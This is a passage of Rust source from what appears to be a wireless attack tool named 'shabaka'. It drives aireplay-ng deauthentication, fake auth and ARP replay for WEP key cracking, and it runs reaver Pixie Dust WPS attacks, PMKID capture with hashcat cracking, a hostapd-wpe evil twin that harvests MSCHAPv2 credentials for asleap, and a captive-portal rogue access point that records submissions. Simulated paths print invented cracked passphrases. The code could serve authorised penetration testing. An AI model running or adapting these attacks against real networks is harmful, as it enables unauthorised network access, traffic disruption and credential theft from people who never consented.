            let body = "# shabaka simulated session: no real handshake, placeholder only\n";
            fs::write(&out, body).map_err(|e| e.to_string())?;
            Ok(format!("placeholder written to {}", out.display()))
        })
    }
}

pub enum Engine {
    Real(Real),
    Sim(Sim),
}

impl Engine {
    pub fn new(simulated: bool) -> Engine {
        if simulated {
            Engine::Sim(Sim::new())
        } else {
            Engine::Real(Real::new())
        }
    }
    pub fn simulated(&self) -> bool {
        matches!(self, Engine::Sim(_))
    }
    pub fn start_scan(&mut self, iface: &str, channel: Option<u16>, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_scan(iface, channel, dir),
            Engine::Sim(s) => s.start_scan(iface, channel, dir),
        }
    }
    pub fn poll_scan(&mut self) -> Vec<Ap> {
        match self {
            Engine::Real(r) => r.poll_scan(),
            Engine::Sim(s) => s.poll_scan(),
        }
    }
    pub fn stop_scan(&mut self) {
        match self {
            Engine::Real(r) => r.stop_scan(),
            Engine::Sim(s) => s.stop_scan(),
        }
    }
    pub fn start_capture(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_capture(iface, bssid, channel, dir),
            Engine::Sim(s) => s.start_capture(iface, bssid, channel, dir),
        }
    }
    pub fn poll_capture(&mut self) -> (u64, u32) {
        match self {
            Engine::Real(r) => r.poll_capture(),
            Engine::Sim(s) => s.poll_capture(),
        }
    }
    pub fn stop_capture(&mut self) {
        match self {
            Engine::Real(r) => r.stop_capture(),
            Engine::Sim(s) => s.stop_capture(),
        }
    }
    pub fn deauth(&mut self, iface: &str, bssid: &str, ssid: &str, client: Option<String>, frames: u32) -> Job {
        match self {
            Engine::Real(r) => r.deauth(iface, bssid, ssid, client, frames),
            Engine::Sim(s) => s.deauth(iface, bssid, ssid, client, frames),
        }
    }
    pub fn clients(&self) -> Vec<Client> {
        match self {
            Engine::Real(r) => r.clients(),
            Engine::Sim(s) => s.clients(),
        }
    }
    pub fn scan_exit(&mut self) -> Option<String> {
        match self {
            Engine::Real(r) => r.scan_exit(),
            Engine::Sim(_) => None,
        }
    }
    pub fn capture_exit(&mut self) -> Option<String> {
        match self {
            Engine::Real(r) => r.capture_exit(),
            Engine::Sim(_) => None,
        }
    }
    pub fn start_scan_target(&mut self, iface: &str, channel: u16, bssid: &str, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_scan_target(iface, channel, bssid, dir),
            Engine::Sim(_) => Ok(()),
        }
    }
    pub fn free_radio(&self, iface: &str) -> Vec<String> {
        match self {
            Engine::Real(r) => r.free_radio(iface),
            Engine::Sim(_) => Vec::new(),
        }
    }
    pub fn capture_cmdline(&self) -> Option<String> {
        match self {
            Engine::Real(r) => r.capture_cmdline(),
            Engine::Sim(_) => None,
        }
    }
    pub fn capture_file(&self) -> Option<std::path::PathBuf> {
        match self {
            Engine::Real(r) => r.capture_file(),
            Engine::Sim(_) => None,
        }
    }
    pub fn scan_file(&self) -> Option<std::path::PathBuf> {
        match self {
            Engine::Real(r) => r.scan_file(),
            Engine::Sim(_) => None,
        }
    }
    pub fn capture_iface(&self) -> Option<String> {
        match self {
            Engine::Real(r) => r.capture_iface(),
            Engine::Sim(_) => None,
        }
    }
    pub fn capture_words(&self) -> Option<String> {
        match self {
            Engine::Real(r) => r.capture_words(),
            Engine::Sim(_) => None,
        }
    }
    pub fn pmkid(&mut self, iface: &str, dir: &Path) -> Job {
        match self {
            Engine::Real(r) => r.pmkid(iface, dir),
            Engine::Sim(s) => s.pmkid(iface, dir),
        }
    }
    pub fn wps(&self, iface: &str) -> Job {
        match self {
            Engine::Real(r) => r.wps(iface),
            Engine::Sim(s) => s.wps(iface),
        }
    }
    pub fn crack(&self, cap: &Path, bssid: &str, list: &Path) -> Job {
        match self {
            Engine::Real(r) => r.crack(cap, bssid, list),
            Engine::Sim(s) => s.crack(cap, bssid, list),
        }
    }
    pub fn crack_hashcat(&self, hash: &Path, list: &Path, dir: &Path) -> Job {
        match self {
            Engine::Real(r) => r.crack_hashcat(hash, list, dir),
            Engine::Sim(s) => s.crack(hash, "", list),
        }
    }
    pub fn export_hashcat(&self, cap: &Path, out: &Path) -> Job {
        match self {
            Engine::Real(r) => r.export_hashcat(cap, out),
            Engine::Sim(s) => s.export_hashcat(cap, out),
        }
    }
    pub fn wps_rows(job: &Job) -> Vec<WpsRow> {
        parse::parse_wash(&job.text())
    }
}

// ---- the paths beyond the four-way handshake ------------------------------
//
// WPS, WEP and the enterprise twin each hold a child process that has to be
// killable on the way out, for the same reason the capture does: the adapter
// goes back to managed mode and nothing of ours keeps the card busy.

pub struct WepRun {
    prefix: PathBuf,
    cap: Option<Child>,
    fake: Option<Child>,
    arp: Option<Child>,
    bssid: String,
    started: Instant,
    budget: Duration,
    ivs: u64,
    key: Option<String>,
    phase: String,
    done: bool,
    note: String,
    /// One stderr file per injection child.
    inject_err: Vec<PathBuf>,
}

impl WepRun {
    fn stop_children(&mut self) {
        for slot in [&mut self.cap, &mut self.fake, &mut self.arp] {
            if let Some(child) = slot.as_mut() {
                let _ = child.kill();
                let _ = child.wait();
            }
            *slot = None;
        }
    }
}

/// What the WEP screen says when the run ends. The injection children each
/// write their own stderr file: a card on the wrong channel, or an AP with no
/// client to replay, is a refusal aireplay-ng prints and then exits, and with
/// that thrown away the run sat at "collecting IVs" and ended at 0 IVs with no
/// reason at all.
/// What the WEP key search says. A aircrack-ng that exited badly did not finish
/// the search, which is not the same as a search that found nothing.
fn wep_crack_note(succeeded: bool, key: Option<String>, text: &str, inject_err: &[PathBuf]) -> String {
    if key.is_some() {
        return "key recovered".to_string();
    }
    if !succeeded {
        let said = text
            .lines()
            .rev()
            .map(|l| l.trim())
            .find(|l| !l.is_empty())
            .unwrap_or("it said nothing");
        return format!("aircrack-ng exited badly, so the key search did not finish: {said}");
    }
    wep_note(&key, true, inject_err)
}

fn wep_note(key: &Option<String>, cap_written: bool, inject_err: &[PathBuf]) -> String {
    if key.is_some() {
        return "key recovered".to_string();
    }
    let base = if cap_written {
        "no key came out of the capture"
    } else {
        "no capture file was written"
    };
    match inject_err.iter().find_map(|p| last_line(p)) {
        Some(said) => format!("{base}: aireplay-ng said {said}"),
        None => base.to_string(),
    }
}

#[derive(Clone, Debug, Default)]
pub struct WepStatus {
    pub phase: String,
    pub ivs: u64,
    pub key: Option<String>,
    pub done: bool,
    pub note: String,
}

#[derive(Clone, Debug, Default)]
pub struct PortalStatus {
    pub running: bool,
    pub hits: Vec<crate::portal::Hit>,
    pub note: String,
    pub url: String,
}

#[derive(Clone, Debug, Default)]
pub struct EntStatus {
    pub running: bool,
    pub tail: Vec<String>,
    pub captures: Vec<Capture>,
    pub note: String,
}

/// The stdout and stderr handles for a daemon we start. They are separate files:
/// two handles on one file share a file offset and overwrite each other's bytes,
/// which is how a hostapd log lost the MSCHAPv2 exchange asleap needs.
/// The passphrase out of a hashcat potfile line. A potfile line is
/// `hash:passphrase`, and a passphrase may itself contain a colon, so the split
/// is at the first colon, not the last.
fn passphrase_from_potfile(text: &str) -> Option<String> {
    for line in text.lines() {
        if line.trim().is_empty() {
            continue;
        }
        // split at the first colon: everything after it is the passphrase, and
        // a passphrase may contain colons of its own
        if let Some((_, pw)) = line.split_once(':') {
            if !pw.is_empty() {
                return Some(pw.to_string());
            }
        }
    }
    None
}

fn log_pair(log: &Path, err: &Path) -> std::io::Result<(fs::File, fs::File)> {
    let out = fs::File::create(log)?;
    let errf = fs::File::create(err)?;
    Ok((out, errf))
}

struct EntProc {
    child: Child,
    log: PathBuf,
    err: PathBuf,
}

/// The deauth attack's argument vector, built in one place so a test can read
/// it. aireplay-ng's own option table puts `-e essid` under the fake auth attack;
/// the deauth attack documents -a, -c and the general options only.
/// hcxdumptool's argument vector, built in one place so a test can read it.
/// The status display flag this used to pass is a 6.x-era option; the file is
/// what the run reads, so nothing needs the flag and nothing breaks when a newer
/// hcxdumptool drops it.
/// What the export says. The file has to be this run's file: a leftover from an
/// earlier export would otherwise pass for a new one.
fn export_result(tool_succeeded: bool, wrote: bool, out: &Path) -> Result<String, String> {
    if tool_succeeded && wrote {
        Ok(format!("hashcat 22000 written to {}", out.display()))
    } else {
        Err("hcxpcapngtool wrote nothing".to_string())
    }
}

fn hcxdumptool_args(iface: &str, dump: &Path) -> Vec<String> {
    vec![
        "-i".to_string(),
        iface.to_string(),
        "-w".to_string(),
        dump.display().to_string(),
    ]
}

fn deauth_args(bssid: &str, ssid: &str, client: Option<&str>, frames: u32, iface: &str) -> Vec<String> {
    let _ = ssid;
    let mut out: Vec<String> = vec![
        "--deauth".to_string(),
        frames.to_string(),
        "-a".to_string(),
        bssid.to_string(),
    ];
    if let Some(c) = client {
        out.push("-c".to_string());
        out.push(c.to_string());
    }
    out.push("--ignore-negative-one".to_string());
    out.push(iface.to_string());
    out
}

/// The monitor interface's own address, which fake auth has to carry.
fn our_mac(iface: &str) -> Option<String> {
    let base = iface.trim_end_matches("mon");
    for name in [iface, base] {
        if let Ok(text) = fs::read_to_string(format!("/sys/class/net/{name}/address")) {
            let mac = text.trim().to_ascii_uppercase();
            if mac.len() == 17 {
                return Some(mac);
            }
        }
    }
    // No made-up address. fake auth and arp replay have to carry the card's own
    // MAC: with anything else the access point ignores them, and the screen went
    // on saying "fake auth, arp replay, collecting IVs".
    None
}

impl Real {
    pub fn wps_attack(&self, iface: &str, bssid: &str, channel: u16, mode: WpsMode) -> Job {
        let args = mode.command(iface, bssid, channel, mode.budget_secs());
        let budget = mode.budget_secs();
        Job::spawn(move |tx| {
            let mut cmd = Command::new(&args[0]);
            cmd.args(&args[1..]);
            let mut child = stream(&mut cmd, &tx)?;
            // reaver runs until it is stopped or it gives up: the window closing
            // is the normal end of the attempt, and the PIN or passphrase it
            // printed are the answer, not the exit status
            let ran = wait_bounded(&mut child, budget)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            if ran == Ran::Window {
                return Ok(format!(
                    "{} finished its {budget}s window ({status})",
                    mode.label()
                ));
            }
            if status.success() {
                Ok(format!("{} finished ({status})", mode.label()))
            } else {
                Err(format!("{} exited {status}: the attempt did not succeed", mode.label()))
            }
        })
    }

    pub fn start_wep(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        self.stop_wep();
        let folder = dir.join("wep");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        let prefix = folder.join("wep");
        let log = folder.join("airodump.log");
        let err = folder.join("airodump.err");
        let (handle, handle2) = log_pair(&log, &err).map_err(|e| e.to_string())?;
        let mut cmd = Command::new(&self.airodump);
        // airodump-ng takes the interface positionally; -i means something else
        // there, so the WEP capture used to be pointed at nothing
        cmd.arg("-w")
            .arg(&prefix)
            .args(["--output-format", "csv,pcap", "--write-interval", "1"])
            .arg("--bssid")
            .arg(bssid)
            .arg("-c")
            .arg(channel.to_string())
            .arg(iface)
            .stdout(Stdio::from(handle))
            .stderr(Stdio::from(handle2))
            .stdin(Stdio::null());
        let cap = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        let mac = match our_mac(iface) {
            Some(mac) => mac,
            None => {
                return Err(format!(
                    "the hardware address of {iface} cannot be read, and fake auth and arp replay must carry it, so nothing was started"
                ))
            }
        };
        // Each injection child gets its own stderr file. A card on the wrong
        // channel, or an access point with no client to replay, is a refusal
        // aireplay-ng prints and then exits; discarding it left the run at
        // "collecting IVs" for four minutes and ended at 0 IVs with no reason.
        let fake_err = folder.join("fakeauth.err");
        let arp_err = folder.join("arpreplay.err");
        let fake = self.inject(&["--fakeauth", "0", "-a", bssid, "-h", &mac, iface], &fake_err);
        let arp = self.inject(&["--arpreplay", "-b", bssid, "-h", &mac, iface], &arp_err);
        self.wep = Some(WepRun {
            prefix,
            cap: Some(cap),
            fake,
            arp,
            bssid: bssid.to_string(),
            started: Instant::now(),
            budget: Duration::from_secs(240),
            ivs: 0,
            key: None,
            phase: "capturing: fake auth, arp replay, collecting IVs".to_string(),
            done: false,
            note: String::new(),
            inject_err: vec![fake_err, arp_err],
        });
        Ok(())
    }

    /// Start one injection child with its own stderr file.
    fn inject(&self, args: &[&str], err: &Path) -> Option<Child> {
        let handle = fs::File::create(err).ok()?;
        Command::new(&self.aireplay)
            .args(args)
            .stdout(Stdio::null())
            .stderr(Stdio::from(handle))
            .stdin(Stdio::null())
            .spawn()
            .ok()
    }

    pub fn poll_wep(&mut self) -> Option<WepStatus> {
        let run = self.wep.as_mut()?;
        if !run.done {
            if let Ok(text) = fs::read_to_string(csv_path(&run.prefix)) {
                let ivs = parse::parse_ivs(&text);
                if ivs > run.ivs {
                    run.ivs = ivs;
                }
            }
            let enough = run.ivs >= 20_000;
            let overtime = run.started.elapsed() > run.budget;
            if enough || overtime {
                run.stop_children();
                let cap = cap_path(&run.prefix);
                if cap.exists() {
                    run.phase = format!("{} IVs: running aircrack-ng", run.ivs);
                    match Command::new("aircrack-ng").arg("-b").arg(&run.bssid).arg(&cap).output() {
                        Ok(out) => {
                            let text = format!(
                                "{}{}",
                                String::from_utf8_lossy(&out.stdout),
                                String::from_utf8_lossy(&out.stderr)
                            );
                            run.key = parse::parse_aircrack_found(&text);
                            run.note = wep_crack_note(out.status.success(), run.key.clone(), &text, &run.inject_err);
                        }
                        Err(e) => run.note = format!("aircrack-ng failed: {e}"),
                    }
                } else {
                    run.note = wep_note(&run.key, false, &run.inject_err);
                }
                run.phase = "done".to_string();
                run.done = true;
            }
        }
        Some(WepStatus {
            phase: run.phase.clone(),
            ivs: run.ivs,
            key: run.key.clone(),
            done: run.done,
            note: run.note.clone(),
        })
    }

    pub fn stop_wep(&mut self) {
        if let Some(mut run) = self.wep.take() {
            run.stop_children();
        }
    }

    pub fn start_enterprise(&mut self, conf: &Path) -> Result<(), String> {
        self.stop_enterprise();
        let log = conf.with_extension("log");
        let err = conf.with_extension("err");
        let (handle, handle2) = log_pair(&log, &err).map_err(|e| e.to_string())?;
        let child = Command::new("hostapd-wpe")
            .arg(conf)
            .stdout(Stdio::from(handle))
            .stderr(Stdio::from(handle2))
            .stdin(Stdio::null())
            .spawn()
            .map_err(|e| format!("could not start hostapd-wpe: {e}"))?;
        self.ent = Some(EntProc { child, log, err });
        Ok(())
    }

    pub fn poll_enterprise(&mut self) -> EntStatus {
        let Some(proc) = self.ent.as_mut() else {
            return EntStatus::default();
        };
        let text = fs::read_to_string(&proc.log).unwrap_or_default();
        let captures = enterprise::parse_captures(&text);
        let running = matches!(proc.child.try_wait(), Ok(None));
        let tail: Vec<String> = text
            .lines()
            .filter(|l| !l.trim().is_empty())
            .rev()
            .take(5)
            .collect::<Vec<_>>()
            .into_iter()
            .rev()
            .map(|l| l.trim_end().to_string())
            .collect();
        let note = if running {
            format!("{} client(s) answered EAP", captures.len())
        } else {
            // A twin that died is not a twin that is idle: the reason is in its
            // own stderr file, and that is what the screen says.
            format!(
                "hostapd-wpe stopped ({} exchange(s) in the log): {}",
                captures.len(),
                death_note(&proc.err, &proc.log)
            )
        };
        EntStatus { running, tail, captures, note }
    }

    pub fn stop_enterprise(&mut self) {
        if let Some(mut proc) = self.ent.take() {
            let _ = proc.child.kill();
            let _ = proc.child.wait();
        }
    }

    pub fn asleap(&self, capture: &Capture, list: &Path) -> Job {
        let args = enterprise::asleap_args(capture, list);
        Job::spawn(move |tx| {
            let mut cmd = Command::new("asleap");
            cmd.args(&args);
            let mut child = stream(&mut cmd, &tx)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            if status.success() {
                Ok(format!("asleap finished ({status})"))
            } else {
                Err(format!("asleap exited {status}"))
            }
        })
    }
}

impl Sim {
    pub fn wps_attack(&self, _iface: &str, bssid: &str, channel: u16, mode: WpsMode) -> Job {
        let bssid = bssid.to_string();
        let _ = channel;
        Job::spawn(move |tx| {
            match (bssid.as_str(), mode) {
                ("5C:A6:E6:1B:22:0A", WpsMode::PixieDust) => {
                    for line in [
                        "[+] Waiting for beacon from 5C:A6:E6:1B:22:0A",
                        "[+] Associated with 5C:A6:E6:1B:22:0A (ESSID: Ahmed_Home)",
                        "[+] Trying pin \"12345670\"",
                        "[+] Sending M1 message",
                        "[+] Received M2 message",
                        "[+] Sending M3 message",
                        "[+] Received M4 message",
                        "[+] Pin cracked in 9 seconds",
                    ] {
                        let _ = tx.send(JobEvent::Line(line.to_string()));
                        thread::sleep(Duration::from_millis(220));
                    }
                    let _ = tx.send(JobEvent::Line("[+] WPS PIN: '12345670'".to_string()));
                    let _ = tx.send(JobEvent::Line("[+] WPA PSK: 'Ahmed2024'".to_string()));
                    let _ = tx.send(JobEvent::Line("[+] AP SSID: 'Ahmed_Home'".to_string()));
                    Ok("pixiedust finished".to_string())
                }
                (_, WpsMode::PixieDust) => {
                    for line in [
                        "[+] Associated with the access point",
                        "[+] Sending M1 message",
                        "[!] Received a NACK: this registrar is not vulnerable to pixiedust",
                    ] {
                        let _ = tx.send(JobEvent::Line(line.to_string()));
                        thread::sleep(Duration::from_millis(260));
                    }
                    Ok("pixiedust finished".to_string())
                }
                _ => {
                    for line in [
                        "[+] Trying pin \"12345670\"",
                        "[!] WARNING: Detected AP rate limiting, waiting 60 seconds",
                        "[!] WPS transaction failed (code 0x03), re-trying last pin",
                    ] {
                        let _ = tx.send(JobEvent::Line(line.to_string()));
                        thread::sleep(Duration::from_millis(260));
                    }
                    Ok("pin attempt finished".to_string())
                }
            }
        })
    }

    pub fn start_wep(&mut self, _iface: &str, _bssid: &str, _channel: u16, _dir: &Path) -> Result<(), String> {
        self.wep_start = Some(Instant::now());
        self.wep_done = false;
        self.wep_key = None;
        Ok(())
    }

    pub fn poll_wep(&mut self) -> Option<WepStatus> {
        let start = self.wep_start?;
        let elapsed = start.elapsed().as_secs_f32();
        let ivs = (elapsed * 8_000.0) as u64;
        if elapsed > 3.0 && !self.wep_done {
            self.wep_done = true;
            self.wep_key = Some("3F:9A:12:BE:77".to_string());
        }
        Some(WepStatus {
            phase: if self.wep_done {
                "done".to_string()
            } else {
                "capturing: fake auth, arp replay, collecting IVs".to_string()
            },
            ivs,
            key: self.wep_key.clone(),
            done: self.wep_done,
            note: if self.wep_done {
                "key recovered (simulated)".to_string()
            } else {
                String::new()
            },
        })
    }

    pub fn stop_wep(&mut self) {
        self.wep_start = None;
    }

    pub fn start_enterprise(&mut self, _conf: &Path) -> Result<(), String> {
        self.ent_start = Some(Instant::now());
        Ok(())
    }

    pub fn poll_enterprise(&mut self) -> EntStatus {
        let Some(start) = self.ent_start else {
            return EntStatus::default();
        };
        let ready = start.elapsed().as_secs_f32() > 1.8;
        let captures = if ready {
            vec![Capture {
                username: "ahmed".to_string(),
                challenge: "3a:4b:5c:6d:7e:8f:90:a1".to_string(),
                response: "11:22:33:44:55:66:77:88:99:aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88".to_string(),
            }]
        } else {
            Vec::new()
        };
        let mut tail = vec![
            "wlan0mon: interface state UNINITIALIZED->ENABLED".to_string(),
            "wlan0mon: AP-ENABLED".to_string(),
        ];
        if ready {
            tail.push("EAP: identity: ahmed".to_string());
            tail.push("mschapv2: challenge/response captured".to_string());
        }
        EntStatus {
            running: true,
            tail,
            note: format!("{} client(s) answered EAP (simulated)", captures.len()),
            captures,
        }
    }

    pub fn stop_enterprise(&mut self) {
        self.ent_start = None;
    }

    pub fn asleap(&self, capture: &Capture, list: &Path) -> Job {
        let list = list.to_path_buf();
        let capture = capture.clone();
        Job::spawn(move |tx| {
            let _ = tx.send(JobEvent::Line(format!("asleap: {} from the twin", capture.username)));
            thread::sleep(Duration::from_millis(700));
            let body = fs::read_to_string(&list).unwrap_or_default();
            if body.lines().any(|l| l.trim() == "Ahmed2024") {
                let _ = tx.send(JobEvent::Line("password:  Ahmed2024".to_string()));
                Ok("asleap finished".to_string())
            } else {
                Ok("no match in the list".to_string())
            }
        })
    }
}

impl Engine {
    pub fn wps_attack(&self, iface: &str, bssid: &str, channel: u16, mode: WpsMode) -> Job {
        match self {
            Engine::Real(r) => r.wps_attack(iface, bssid, channel, mode),
            Engine::Sim(s) => s.wps_attack(iface, bssid, channel, mode),
        }
    }
    pub fn start_wep(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_wep(iface, bssid, channel, dir),
            Engine::Sim(s) => s.start_wep(iface, bssid, channel, dir),
        }
    }
    pub fn poll_wep(&mut self) -> Option<WepStatus> {
        match self {
            Engine::Real(r) => r.poll_wep(),
            Engine::Sim(s) => s.poll_wep(),
        }
    }
    pub fn stop_wep(&mut self) {
        match self {
            Engine::Real(r) => r.stop_wep(),
            Engine::Sim(s) => s.stop_wep(),
        }
    }
    pub fn start_enterprise(&mut self, conf: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_enterprise(conf),
            Engine::Sim(s) => s.start_enterprise(conf),
        }
    }
    pub fn poll_enterprise(&mut self) -> EntStatus {
        match self {
            Engine::Real(r) => r.poll_enterprise(),
            Engine::Sim(s) => s.poll_enterprise(),
        }
    }
    pub fn stop_enterprise(&mut self) {
        match self {
            Engine::Real(r) => r.stop_enterprise(),
            Engine::Sim(s) => s.stop_enterprise(),
        }
    }
    pub fn asleap(&self, capture: &Capture, list: &Path) -> Job {
        match self {
            Engine::Real(r) => r.asleap(capture, list),
            Engine::Sim(s) => s.asleap(capture, list),
        }
    }
}

impl Real {
    pub fn start_portal(&mut self, ssid: &str, channel: u16, iface: &str, dir: &Path) -> Result<(), String> {
        self.stop_portal();
        let folder = dir.join("portal");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        let conf = folder.join("hostapd.conf");
        fs::write(&conf, crate::portal::ap_config(ssid, channel, iface)).map_err(|e| e.to_string())?;
        let log = folder.join("hostapd.log");
        let err = folder.join("hostapd.err");
        let (handle, handle2) = log_pair(&log, &err).map_err(|e| e.to_string())?;
        let child = Command::new("hostapd")
            .arg(&conf)
            .stdout(Stdio::from(handle))
            .stderr(Stdio::from(handle2))
            .stdin(Stdio::null())
            .spawn()
            .map_err(|e| format!("could not start hostapd: {e}"))?;
        let portal = crate::portal::Portal::start(80)?;
        self.portal = Some(portal);
        self.portal_ap = Some(EntProc { child, log, err });
        Ok(())
    }

    pub fn poll_portal(&mut self) -> PortalStatus {
        let (hits, port) = match self.portal.as_ref() {
            Some(p) => (p.hits(), p.port),
            None => return PortalStatus::default(),
        };
        let alive = matches!(
            self.portal_ap.as_mut().map(|p| p.child.try_wait()),
            Some(Ok(None))
        );
        let host = crate::portal::local_ip().unwrap_or_else(|| "this-machine".to_string());
        let (devices, submissions) = crate::portal::tally(&hits);
        PortalStatus {
            running: alive,
            note: format!("{devices} device(s) reached the page, {submissions} sent something"),
            url: format!("http://{host}:{port}/"),
            hits,
        }
    }

    pub fn stop_portal(&mut self) {
        if let Some(portal) = self.portal.take() {
            portal.stop();
        }
        if let Some(mut ap) = self.portal_ap.take() {
            let _ = ap.child.kill();
            let _ = ap.child.wait();
        }
    }
}

impl Sim {
    pub fn start_portal(&mut self, _ssid: &str, _channel: u16, _iface: &str, _dir: &Path) -> Result<(), String> {
        self.portal_start = Some(Instant::now());
        Ok(())
    }

    pub fn poll_portal(&mut self) -> PortalStatus {
        use crate::portal::{Hit, Kind};
        let Some(start) = self.portal_start else {
            return PortalStatus::default();
        };
        let elapsed = start.elapsed().as_secs_f32();
        let mut hits = Vec::new();
        if elapsed > 0.8 {
            hits.push(Hit { at: "03:21:04".into(), device: "192.168.50.11".into(), kind: Kind::Page });
        }
        if elapsed > 1.4 {
            hits.push(Hit { at: "03:21:09".into(), device: "192.168.50.12".into(), kind: Kind::Page });
        }
        if elapsed > 2.0 {
            hits.push(Hit { at: "03:21:16".into(), device: "192.168.50.11".into(), kind: Kind::Submission });
        }
        if elapsed > 2.6 {
            hits.push(Hit { at: "03:21:31".into(), device: "192.168.50.14".into(), kind: Kind::Page });
        }
        let (devices, submissions) = crate::portal::tally(&hits);
        PortalStatus {
            running: true,
            note: format!("{devices} device(s) reached the page, {submissions} sent something (simulated)"),
            url: "http://192.168.50.1:80/".to_string(),
            hits,
        }
    }

    pub fn stop_portal(&mut self) {
        self.portal_start = None;
    }
}

impl Engine {
    pub fn start_portal(&mut self, ssid: &str, channel: u16, iface: &str, dir: &Path) -> Result<(), String> {
        match self {
            Engine::Real(r) => r.start_portal(ssid, channel, iface, dir),
            Engine::Sim(s) => s.start_portal(ssid, channel, iface, dir),
        }
    }
    pub fn poll_portal(&mut self) -> PortalStatus {
        match self {
            Engine::Real(r) => r.poll_portal(),
            Engine::Sim(s) => s.poll_portal(),
        }
    }
    pub fn stop_portal(&mut self) {
        match self {
            Engine::Real(r) => r.stop_portal(),
            Engine::Sim(s) => s.stop_portal(),
        }
    }
}

#[cfg(test)]
mod bounded_tests {
    use super::*;

    #[test]
    fn a_command_that_finishes_returns_its_output() {
        let mut child = Command::new("echo")
            .arg("hello")
            .stdout(Stdio::null())
            .spawn()
            .expect("echo should run");
        assert_eq!(wait_bounded(&mut child, 5), Ok(Ran::Exited));
    }

    #[test]
    fn a_command_that_never_exits_ends_at_the_window_and_is_not_an_error() {
        // hcxdumptool and wash are like this: they collect until stopped, so
        // the window closing is the end of collection, not a failure
        let mut child = Command::new("sleep")
            .arg("30")
            .stdout(Stdio::null())
            .spawn()
            .expect("sleep should run");
        let started = Instant::now();
        assert_eq!(wait_bounded(&mut child, 1), Ok(Ran::Window));
        assert!(started.elapsed() < Duration::from_secs(10), "the kill did not happen promptly");
        assert!(child.try_wait().map(|s| s.is_some()).unwrap_or(false), "the child is reaped");
    }
}

#[cfg(test)]
mod death_note_tests {
    use super::*;
    use std::io::Write;

    fn write(name: &str, body: &str) -> PathBuf {
        let path = std::env::temp_dir().join(format!("shabaka-{}-{name}", std::process::id()));
        let mut f = fs::File::create(&path).unwrap();
        f.write_all(body.as_bytes()).unwrap();
        path
    }

    #[test]
    fn terminal_escapes_never_reach_the_screen() {
        let s = "\u{1b}[31mioctl(SIOCSIWMODE) failed\u{1b}[0m";
        assert_eq!(strip_ansi(s), "ioctl(SIOCSIWMODE) failed");
    }

    #[test]
    fn the_real_stderr_line_is_the_one_reported() {
        let err = write("err1", "\u{1b}[1msomething else\u{1b}[0m\nioctl(SIOCSIWMODE) failed! (Operation not permitted)\n");
        let log = write("log1", "");
        let note = death_note(&err, &log);
        assert!(note.contains("ioctl(SIOCSIWMODE) failed"), "{note}");
        assert!(!note.contains('\u{1b}'), "escape sequences must not survive: {note}");
    }

    #[test]
    fn a_tool_that_only_used_stdout_still_gets_its_line_shown() {
        let err = write("err2", "");
        let log = write("log2", "\r\nFailed to set the interface up\r\n");
        assert_eq!(death_note(&err, &log), "Failed to set the interface up");
    }

    #[test]
    fn a_silent_failure_says_it_was_silent_rather_than_nothing() {
        let err = write("err3", "   \n\r\n");
        let log = write("log3", "");
        let note = death_note(&err, &log);
        assert!(note.contains("wrote nothing"), "{note}");
        assert!(!note.trim().is_empty());
    }

    #[test]
    fn a_long_line_is_capped_so_the_footer_still_fits() {
        let long = "x".repeat(500);
        let err = write("err4", &long);
        let log = write("log4", "");
        let note = death_note(&err, &log);
        assert!(note.chars().count() <= 220, "{} chars", note.chars().count());
        assert!(note.ends_with("..."), "{note}");
    }
}

#[cfg(test)]
mod capture_start_tests {
    use super::*;

    #[test]
    fn the_capture_command_locks_the_channel_and_records_everything_on_it() {
        let args = capture_args(Path::new("/tmp/s/captures/handshake"), 11, "wlan1mon");
        assert_eq!(
            args,
            vec!["-w", "/tmp/s/captures/handshake", "--output-format", "csv,pcap", "-c", "11", "wlan1mon"]
        );
        assert!(
            !args.iter().any(|a| a == "--bssid"),
            "a bssid filter that does not match the radio writes an empty capture"
        );
    }

    #[test]
    fn another_airodump_on_the_same_radio_is_found_and_one_on_another_radio_is_left_alone() {
        let cmdlines = vec![
            (11, "airodump-ng -w /tmp/scan --output-format csv,pcap wlan1mon".to_string()),
            (12, "airodump-ng -w /tmp/other wlan0mon".to_string()),
            (13, "shabaka".to_string()),
            (14, "/usr/bin/airodump-ng wlan1mon".to_string()),
        ];
        assert_eq!(foreign_airodumps(&cmdlines, "wlan1mon"), vec![11, 14]);
        assert!(foreign_airodumps(&cmdlines, "wlan9mon").is_empty());
    }
}
#[cfg(test)]
mod stub_airodump_tests {
    //! The capture path, driven for real against a stub airodump-ng that writes
    //! a real .cap and a real two-section CSV. No radio, no aircrack-ng, no
    //! airodump-ng installed: if the stage cannot see a handshake in a capture
    //! that demonstrably holds one, the bug is in this code.

    use super::*;
    use std::io::Write;

    const BSSID: &str = "5C:A6:E6:1B:22:0A";

    /// A stub that behaves like airodump-ng where it matters: it takes the
    /// arguments, writes `<prefix>-01.cap` and `<prefix>-01.csv`, and keeps
    /// running.
    fn stub(dir: &Path, cap: &[u8], csv: &str) -> String {
        let cap_path = dir.join("fixture.cap");
        let csv_path = dir.join("fixture.csv");
        std::fs::write(&cap_path, cap).unwrap();
        std::fs::write(&csv_path, csv).unwrap();
        let script = dir.join("airodump-stub");
        let body = format!(
            "#!/bin/sh\nprefix=\"\"\nwhile [ $# -gt 0 ]; do\n  case \"$1\" in\n    -w) shift; prefix=\"$1\";;\n  esac\n  shift\ndone\ncp {cap} \"${{prefix}}-01.cap\"\ncp {csv} \"${{prefix}}-01.csv\"\nsleep 30\n",
            cap = cap_path.display(),
            csv = csv_path.display()
        );
        let mut f = std::fs::File::create(&script).unwrap();
        f.write_all(body.as_bytes()).unwrap();
        drop(f);
        let mut perms = std::fs::metadata(&script).unwrap().permissions();
        use std::os::unix::fs::PermissionsExt;
        perms.set_mode(0o755);
        std::fs::set_permissions(&script, perms).unwrap();
        script.display().to_string()
    }

    fn work_dir(name: &str) -> std::path::PathBuf {
